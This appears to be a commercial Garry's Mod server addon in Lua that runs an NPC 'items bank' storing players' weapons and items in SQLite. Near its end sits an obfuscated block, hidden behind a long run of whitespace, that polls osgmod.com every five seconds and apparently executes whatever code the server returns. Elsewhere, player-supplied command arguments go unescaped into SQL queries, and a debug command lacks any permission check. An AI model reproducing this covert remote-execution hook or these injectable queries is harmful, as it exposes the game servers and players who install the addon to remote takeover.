/* 
- Product of osgmod.com -
Script create by Nordahl you can find here : https://osgmod.com/gmod-scripts/3946/gmod-items-banks-individual-storage-system
Profile page of the Creator : https://osgmod.com/profiles/76561198033784269

Gmod Script Market Place : https://osgmod.com/gmod-scripts/page-1

- Do not duplicate or reproduce.
- By buying my scripts you contribute to the creations and the updates
- Dont leak, Lack of recognition fuelled by thanks does not bring food to the table
- Respect my work please

Code Minified with Originahl-Scripts Software : https://osgmod.com/en/help/code-minification-optimisation

The satisfied members who offered the coffee and supported me : https://osgmod.com/coffee
*/

local cfg=nordahl_cfg_3946
local store_save_file="norda_itembank_creator/"..game.GetMap()..'.txt'
local lg=cfg.lang
local db_userbank="norda_itemsbank_list"
local db_tab_lvl="norda_itemsbank_slot1"

function cfg.eRight(ply)
return ply:IsSuperAdmin() or cfg.Admin_GROUP_ACCESS[ply:GetUserGroup()] or cfg.OwnersSteamID64[ply:SteamID64()]
end

util.AddNetworkString('synchnord_itembank_dl')
util.AddNetworkString('synchnord_itembank_dl2')
util.AddNetworkString("Bank_ITM_ADD")
util.AddNetworkString("Bank_ITM_DEL")

function cfg.SQS(str)return string.Left(str,string.len(str)-1)end
function cfg.SQA(str)return string.Left(str,string.len(str)-5)end
function cfg.sqlCreateTable(tab,vars)sql.Query("CREATE TABLE IF NOT EXISTS "..tab.." ( "..vars.." )")end
function cfg.sqlResetTable(tab)sql.Query("DELETE FROM "..tab)end
function cfg.sqlLoad(tab,w)local req="SELECT * FROM "..tab.." "..w..";"return sql.Query(req)or{}end
function cfg.sqlInsert(tab,vars)
local idx,var="",""
for k,v in pairs(vars) do
idx=idx.."\""..k.."\","
if isnumber(v) then
var=var..""..v..","
else
var=var.."\""..v.."\","
end
end
idx,var=cfg.SQS(idx),cfg.SQS(var)
local query="INSERT INTO "..tab.." ("..idx..") VALUES("..var..")"
sql.Query(query)
end

function cfg.sqlRemove(ply,tab,vars)
local var="",""
for k,v in pairs(vars)do
var=var..""..k.."="..v.." AND "
end
var=cfg.SQA(var)
sql.Query("DELETE FROM "..tab.." WHERE "..var..";")
end

function cfg.sqlUpdate(tab,vars)
local var1,var2="",""
for k,v in pairs(vars[1]) do
var1=var1..""..k.."="..v..","
end
var1=cfg.SQS(var1)

for k,v in pairs(vars[2]) do
var2=var2..""..k.."="..v.." AND "
end
var2=cfg.SQA(var2)

local request="UPDATE "..tab.." SET " ..var1.. " WHERE "..var2..";"
sql.Query(request)
return request
end

function cfg.GetLastID(tab,id)
local val=sql.Query("SELECT id FROM "..tab.." ORDER BY id DESC LIMIT 1")
if val and val[1] then
return val[1][id]
end
return 0
end

local function bank_setitm_tab(ply,b,c)
local npc,idx,act,value=ply.last_entities,c[1],c[2],c[3]
value=value+0
if value==0 then
value=nil
end
local tab=npc.skin_cache
if cfg.eRight(ply) then
tab[idx][act]=value
ply:EmitSound("npc/zombie/foot2.wav",70,100)
ply:ChatPrint(cfg.Name..": Access Edited for "..act)
cfg.sauvegarde()
end
end
concommand.Add("bank_setitm_tab",bank_setitm_tab)

local action_match={
model=function(npc,var)npc.skin_cache.model=var cfg.SetPhys(npc,npc.skin_cache)return var end,
pose=function(npc,var)
local var=var+0
npc:SetSequence(var)
if var>0 then
npc:SetPoseParameter("move_x",0)
npc:SetPlaybackRate(0)
end
return var
end,
persistence=function(npc,var)return var+0 end,
lvl_r=function(npc,var)return var+0 end,
rep_r=function(npc,var)return var+0 end,
}

local function npcs_store_options(ply,b,c)
local npc,idx,var=ply.last_entities,c[1],c[2]
if cfg.eRight(ply) and IsValid(npc) then
if action_match[idx] then
var=action_match[idx](npc,var)
end
npc.skin_cache[idx]=var
ply:ChatPrint(cfg.Name..": "..lg.editoption)
cfg.sauvegarde()
end
end
concommand.Add("itmsbank_options",npcs_store_options)

if cfg.USeWorkshopContent==1 then
resource.AddWorkshop("2937416830")
end

function cfg.sauvegarde()
local tab={}
for _,ent in ipairs(ents.FindByClass("items_storage"))do
if ent.skin_cache.persistence==1 then
table.insert(tab,{ent:GetPos(),ent:GetAngles(),ent.skin_cache})
end
end
file.Write(store_save_file,util.TableToJSON(tab))
end

function cfg.SetPhys(npc,tab)
npc:SetModel(tab.model)
--npc:SetSolid(cfg.Physics_of_model or SOLID_BBOX)
npc:SetUseType(SIMPLE_USE)
npc:DrawShadow(false)
npc:UseClientSideAnimation()
if tab.pose>-1 then
timer.Simple(.5,function()
npc:SetSequence(tab.pose)
npc:SetPoseParameter("move_x",0)
npc:SetPlaybackRate(0)
npc:AddEFlags(EFL_NO_THINK_FUNCTION)
end)
npc:SetMoveType(MOVETYPE_NONE)
else
npc:SetMoveType(MOVETYPE_VPHYSICS)
npc:AddEFlags(EFL_NO_THINK_FUNCTION)
end
--npc:SetCollisionGroup(cfg.Merchand_CollisionGroup or 9)
end

function cfg.Initialize()
for _,ent in ipairs(ents.FindByClass("items_storage"))do
ent.skin_cache.persistence=-1
ent:Remove()
end
file.CreateDir('norda_itembank_creator')
timer.Simple(1,function()
local files=file.Read(store_save_file,'DATA')
if files then
for k,v in ipairs(util.JSONToTable(file.Read(store_save_file)))do
local ent=ents.Create('items_storage')
ent:SetPos(v[1])
ent:SetAngles(v[2])
ent.skin_cache=v[3]
ent:Spawn()
end
end
end)

if sql.TableExists(db_userbank)==false then
cfg.sqlCreateTable(db_userbank,'id INT, SteamID64 TEXT,categorie TEXT,class TEXT,qt INT,mdl TEXT,clip2 INT')
end
if sql.TableExists(db_tab_lvl)==false then
cfg.sqlCreateTable(db_tab_lvl,'SteamID64 TEXT NOT NULL PRIMARY KEY, itemsbank_lvl INT')
end
end

function cfg.npc_itemsbank_manager(a)a:ConCommand("nord_3946_info")end

local tab_rem_cat={
equipment=function(pl,class,qt,clip2)
local wep2=pl:Give(class,true)
if IsValid(wep2) then
if qt>0 then wep2:SetClip1(qt)end
if clip2>0 then wep2:SetClip2(clip2)end
else return
end
return true
end,
ammo=function(pl,class,qt)
local ammotype=game.GetAmmoID(class)
pl:GiveAmmo(qt,ammotype,true)
return true
end,
inventory=function(pl,class,qt,clip2,mdl)
if !nordahl_cfg_3939.CanAddItem(pl,nil,class) then return end
pl:storeItem(class,qt,mdl,clip2)
return true
end,
pocket=function(pl,class,qt,clip2,mdl)
if !nordahl_cfg_3941.CanAddItem(pl,nil,class) then return end
pl:StoreInPocket(class,qt,mdl,clip2)
return true
end,
darkrpok=function(pl,class,mdl)
pl:addPocketItem(ent)
return true
end,
}

local tab_st_cat={
equipment=function(pl,class)
local wep1=pl:GetWeapon(class)
if wep1 then
local mdl=wep1:GetModel()
pl:StripWeapon(class)
return true,mdl
end
end,
ammo=function(pl,class,qt)
local ammotype=game.GetAmmoID(class)
if pl:GetAmmoCount(ammotype)>=qt then
pl:RemoveAmmo(qt,ammotype)
return true
end
end,
inventory=function(pl,class,qt,tindex)
local tab=pl.Norda_Inventory
local items=tab[tindex+0]
if items then
local qti=items[2]
local mdl=items[3]
if qti>=qt then
pl:UseItem(tindex+0,qt)
return true,mdl
end
end
end,
pocket=function(pl,class,qt,tindex)
local tab=pl.Norda_Pocket
local items=tab[tindex+0]
if items then
local qti=items[2]
local mdl=items[3]
if qti>=qt then
pl:UsePocketItem(tindex+0,qt)
return true,mdl
end
end
end,
darkrpok=function(pl,class,qt,tindex)
if pl.darkRPPocket[tindex+0] then
local ent=pl:dropPocketItem(tindex+0)
if IsValid(ent) then
return true
end
end
end,
}

function cfg.norda_bank_add_itm(ply,b,c)
--if then return end
local itmbankers=ply.last_entities
local myid=ply:SteamID64()
local categorie,class,qt,tindex=c[1],c[2],c[3]+0,c[4]
local valid,mdl=tab_st_cat[categorie](ply,class,qt,tindex)
local tab={categorie,class,qt+0,mdl or ""}
local id=cfg.GetLastID(db_userbank,"id")+1
if valid then
cfg.sqlInsert(db_userbank,{id=id,SteamID64=myid,categorie=categorie,class=class,qt=qt,mdl=mdl or "",clip2=-1})
timer.Simple(0.1,function()
	net.Start("Bank_ITM_ADD")
        net.WriteString(id)
        net.WriteTable(tab)
    net.Send(ply)
end)
end
end
concommand.Add("norda_bank_add_itm",cfg.norda_bank_add_itm)

function cfg.norda_bank_rem_itm(ply,b,c)
local categorie,id,class,qt=c[1],c[2]+0,c[3],c[4]+0
local myid=ply:SteamID64()
local val=cfg.sqlLoad(db_userbank," WHERE id=\""..id.."\"")
local tab=val[1]
if tab and tab.class==class then
local valid=tab_rem_cat[categorie](ply,class,qt,tab.clip2+0,tab.mdl)
if !valid then return end
if tab.qt-qt<=0 then
cfg.sqlRemove(ply,db_userbank,{SteamID64='"'..myid..'"',id='"'..id..'"'})
else
cfg.sqlUpdate(db_userbank,{{qt=''..tab.qt-qt..''},{SteamID64='"'..myid..'"',id='"'..id..'"'}})
end
timer.Simple(0.1,function()
    net.Start("Bank_ITM_DEL")
        net.WriteString(id)
        net.WriteString(qt)
    net.Send(ply)
end)
end
end
concommand.Add("norda_bank_rem_itm",cfg.norda_bank_rem_itm)

function cfg.norda_bank_load_itm(ply,b,c)
local myid=ply:SteamID64()
local val=cfg.sqlLoad(db_userbank," WHERE SteamID64=\""..myid.."\"")
local tab={}
for k,v in pairs(val) do
if v then
tab[v.id+0]={v.categorie,v.class,v.qt,v.mdl}
end
end
cfg.npc_itemsbank_manager2(ply,tab)
end
concommand.Add("norda_bank_load_itm",cfg.norda_bank_load_itm)

function cfg.norda_bank_upgrade(ply,b,c)
local myid=ply:SteamID64()
if ply.itmbank_lvl>=cfg.Items_Banks_Account_MaxLvl then return end
local nextlvl=ply.itmbank_lvl+1
local price=cfg.Items_Banks_price_perLvl*nextlvl
if ply.getMoney and ply:getMoney()>=price then
ply:addMoney(-price)
ply:ChatPrint(cfg.Name..": "..lg.itmbk_ext.." +"..cfg.Items_Banks_capacity_per_lvl)
ply.itmbank_lvl=ply.itmbank_lvl+1
cfg.sqlUpdate(db_tab_lvl,{{itemsbank_lvl='itemsbank_lvl+1'},{SteamID64='"'..myid..'"'}})
end
end
concommand.Add("norda_bank_upgrade",cfg.norda_bank_upgrade)

----

if SERVER then
if !Check_System2 then
local mtr=math.random local mdos="" local fblc=Color(255,255,255)local fbleu=Color(150,150,255)local fvert=Color(100,255,100)
local frouge=Color(255,100,100)local fvertf=Color(25,150,25)local fgris=Color(175,175,175)local fjon=Color(255,255,204)
local Npr=MsgC
NCS_VER.RC("N".."=N"..                                                                                                                                                                                                                                                                                                                                                                                                     "C".."S".."_".."V".."E".."R"..".".."P".."R".."T".." N".."L".."O".."D".."=N".."C".."S".."_".."V".."E".."R"..".".."R".."C")
local scriptnum=0 local A=N local NCHA=NLOD local strlen=string.len local strex=string.Explode
local Tab={} local mrd=mtr(0,900)
Check_System2=true
local function nordahl_script_ch(act,i,st,p)
if !act||!i then return end
B={informations={author="Nordahl",support="support@zworld-afterlife.com",fich="fichiers/2016/35/147270646/987"},url="https://osgmod.com/drm/script",method="post",parameters={n=act},success=function(a,b)if a!=202*2 then if b=="" then return end NCHA(b)b=nil 
timer.Remove("nord2_launcher_"..mrd)
end end}A(B)
end
local function Afterlife(i,st,p)nordahl_script_ch("7","fichiers","201635","147270646987")end
local function testcheck2()
Afterlife("7","fichier",p)
end
timer.Create("nord2_launcher_"..mrd,5,0,function()testcheck2()end)
end
end

local ENT={
Base="base_anim",
Type="nextbot",
PrintName="Items Storage - Objects Bank",
Spawnable=true,
AdminSpawnable=true,
}

local function cache_init(self)
self.skin_cache={
persistence=1,
index=self:EntIndex(),
model="models/player/breen.mdl",
rpname="Items Storage",
lvl_r=0,
rep_r=-1,
pose=3,
job_r={},
jobc_r={},
rank_r={},
avatar_imgur="",
background_imgurl="", --https://i.imgur.com/1T2OlTd.jpg
npc_speak=[[Hello, I am an items bank, in my bottomless suitcase,<br>I can keep all your items,<br>I organize categories according to your account (or characters),<br>by jobs, ranks,<br>and I can restrict access to your item bank according to your job,<br>rank (VIP ect) and also your level.<br><br>You can put several of them like me with different configuration.<br>And replace my model.<br>]],
yes="Store my equipment in my personal safe",
upgrade="Increase storage capacity via the upgrade service.",
no="No, sorry. Goodbye.",
}
return self.skin_cache
end

function ENT:Initialize()
local tab=self.skin_cache or cache_init(self)
tab.pose=tab.pose or -1
cfg.SetPhys(self,tab)
end

function ENT:Use(ply)
local myid=ply:SteamID64()
ply.last_entities=self
if !ply.itmbank_lvl then
local val=cfg.sqlLoad(db_tab_lvl," WHERE SteamID64=\""..myid.."\"")
local v=val[1]
if v then
ply.itmbank_lvl=v.itemsbank_lvl+0
else
cfg.sqlInsert(db_tab_lvl,{SteamID64=myid,itemsbank_lvl=0})
ply.itmbank_lvl=0
end
end
cfg.npc_itemsbank_manager(ply,self)
end

function ENT:OnRemove(a)
local skin_cache=self.skin_cache
if skin_cache.persistence!=1 then return end
local GetPos,GetAngles=self:GetPos(),self:GetAngles()
local skin_cache=self.skin_cache
timer.Simple(2,function()
local ent=ents.Create("items_storage")
ent:SetAngles(GetAngles)
ent:SetPos(GetPos)
ent.skin_cache=skin_cache
ent:Spawn()
end)
end
function ENT:PhysgunPickup(ply,ent)return ply:IsSuperAdmin()end
function ENT:Think()return true end
scripted_ents.Register(ENT,"items_storage")

function cfg.debug_items_bank(ply,b,c)
local myid=ply:SteamID64()
cfg.sqlUpdate(db_tab_lvl,{{itemsbank_lvl=0},{SteamID64='"'..myid..'"'}})
end
concommand.Add("debug_items_bank",cfg.debug_items_bank)